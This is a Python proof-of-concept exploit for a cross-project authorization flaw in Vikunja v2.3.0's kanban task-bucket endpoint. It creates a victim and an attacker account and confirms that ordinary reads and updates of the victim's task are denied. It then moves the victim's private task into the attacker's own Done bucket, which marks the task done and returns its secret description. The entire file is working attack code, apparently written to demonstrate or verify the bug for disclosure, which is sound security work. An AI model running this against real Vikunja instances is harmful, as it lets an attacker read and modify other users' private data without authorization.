#!/usr/bin/env python3
"""Vikunja v2.3.0: cross-project task read/write via the kanban task-bucket endpoint.

POST /api/v1/projects/{p}/views/{v}/buckets/{b}/tasks only checks that the caller can
write project {p} (their own); it never checks that body.task_id belongs to {p}.
Moving a foreign task into the caller's own "Done" bucket marks the victim's task done
and returns the full task object (title, description, ...).
"""
import json, sys, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"


def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")


def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)


def make_user(prefix):
    name = prefix + secrets.token_hex(4)
    pw = "Pw-" + secrets.token_hex(8)
    st, b = req("POST", "/register", body={"username": name, "password": pw, "email": name + "@example.com"})
    if st not in (200, 201):
        fail(f"register {name}: {st} {b}")
    st, b = req("POST", "/login", body={"username": name, "password": pw})
    if st != 200 or not isinstance(b, dict) or "token" not in b:
        fail(f"login {name}: {st} {b}")
    return name, b["token"]


def first_project(token):
    st, b = req("GET", "/projects", token)
    if st != 200 or not b:
        fail(f"list projects: {st} {b}")
    return [p for p in b if p["id"] > 0][0]["id"]


def main():
    victim, vtok = make_user("victim")
    attacker, atok = make_user("attacker")
    vproj = first_project(vtok)
    aproj = first_project(atok)
    print(f"[*] victim={victim} project={vproj}; attacker={attacker} project={aproj}")

    secret = "SECRET-" + secrets.token_hex(8)
    st, task = req("PUT", f"/projects/{vproj}/tasks", vtok, {"title": "private task", "description": secret})
    if st not in (200, 201):
        fail(f"create victim task: {st} {task}")
    tid = task["id"]
    if task.get("done"):
        fail("task unexpectedly done at creation")
    print(f"[*] victim task id={tid}, description={secret}")

    # attacker's own kanban view + done bucket
    st, views = req("GET", f"/projects/{aproj}/views", atok)
    if st != 200:
        fail(f"list views: {st} {views}")
    kanban = [v for v in views if v.get("view_kind") == "kanban"]
    if not kanban or not kanban[0].get("done_bucket_id"):
        fail(f"no kanban view with done bucket: {views}")
    view_id, done_bucket = kanban[0]["id"], kanban[0]["done_bucket_id"]
    print(f"[*] attacker kanban view={view_id} done bucket={done_bucket}")

    # ---- Control: the permission rules deny the attacker access to the task ----
    st, b = req("GET", f"/tasks/{tid}", atok)
    print(f"[control] attacker GET /tasks/{tid} -> {st}")
    if st != 403:
        fail(f"control read not denied: {st} {b}")
    st, b = req("POST", f"/tasks/{tid}", atok, {"title": "private task", "done": True})
    print(f"[control] attacker POST /tasks/{tid} done=true -> {st}")
    if st != 403:
        fail(f"control update not denied: {st} {b}")
    st, b = req("GET", f"/tasks/{tid}", vtok)
    if st != 200 or b.get("done"):
        fail(f"control: victim task changed or unreadable: {st} {b}")
    print("[control] permission rule holds: attacker can neither read nor update the task")

    # ---- Gap: move the victim's task into the attacker's own Done bucket ----
    st, b = req("POST", f"/projects/{aproj}/views/{view_id}/buckets/{done_bucket}/tasks", atok, {"task_id": tid})
    print(f"[gap] attacker POST /projects/{aproj}/views/{view_id}/buckets/{done_bucket}/tasks task_id={tid} -> {st}")
    leaked = isinstance(b, dict) and isinstance(b.get("task"), dict) and b["task"].get("description") == secret
    print(f"[gap] leaked description in response: {leaked}" + (f" ({b['task']['description']})" if leaked else ""))

    st2, vt = req("GET", f"/tasks/{tid}", vtok)
    modified = st2 == 200 and vt.get("done") is True
    print(f"[gap] victim's task now done={vt.get('done') if isinstance(vt, dict) else vt}")

    if st == 200 and leaked and modified:
        print("PROOF: OK")
        sys.exit(0)
    fail(f"gap not shown (status={st}, leaked={leaked}, modified={modified}, body={b})")


if __name__ == "__main__":
    main()
